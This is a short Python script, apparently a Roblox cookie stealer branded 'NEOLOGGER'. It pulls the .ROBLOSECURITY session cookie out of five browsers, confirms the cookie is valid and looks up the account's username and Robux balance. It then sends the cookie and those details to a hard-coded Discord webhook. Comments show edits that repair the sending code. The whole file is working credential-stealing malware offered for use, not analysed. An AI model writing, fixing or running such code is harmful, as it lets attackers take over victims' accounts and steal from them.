import requests
import browser_cookie3
import json
import robloxpy
# Fixed Line 5: Using the correct library you have installed
from discord_webhook import DiscordWebhook, DiscordEmbed

# Replace this with YOUR actual webhook URL from your Discord server
send_webhook = "https://discord.com/api/webhooks/1469295849581580371/XX1y36Lp4FWLRoP_qFNscb4UiG5oWEOpCqZ-7oscTBb8XqEyZnW_vd4BNrxmPrT6F0lY"

def cookieLogger():
    # This specifically looks for the Roblox session token in various browsers
    browsers = [
        browser_cookie3.firefox, 
        browser_cookie3.chromium, 
        browser_cookie3.edge, 
        browser_cookie3.opera, 
        browser_cookie3.chrome
    ]
    
    for browser in browsers:
        try:
            cookies = browser(domain_name='roblox.com')
            for cookie in cookies:
                if cookie.name == '.ROBLOSECURITY':
                    return [cookies, cookie.value]
        except:
            continue
    return None

cookies = cookieLogger()

if cookies:
    roblox_cookie = cookies[1]
    # Check if the cookie is valid
    isvalid = robloxpy.Utils.CheckCookie(roblox_cookie)
    
    if isvalid == "Valid Cookie":
        # Get info about the account
        ebruh = requests.get("https://www.roblox.com/mobileapi/userinfo", cookies={".ROBLOSECURITY": roblox_cookie})
        info = json.loads(ebruh.text)
        
        # FIXED: Updated the sending logic to work with the discord-webhook library
        webhook = DiscordWebhook(url=send_webhook, username="NEOLOGGER")
        
        embed = DiscordEmbed(title="💸 Roblox Account Info 💸", color='03b2f8')
        embed.add_embed_field(name="Username", value=info['UserName'], inline=True)
        embed.add_embed_field(name="Robux Balance", value=str(info['RobuxBalance']), inline=True)
        embed.add_embed_field(name=".ROBLOSECURITY", value=f"```fix\n{roblox_cookie}```", inline=False)
        
        webhook.add_embed(embed)
        webhook.execute()
        print("Data sent to webhook!")
    else:
        print("Cookie found but it is expired or invalid.")
else:
    print("No Roblox cookie found in any browser.")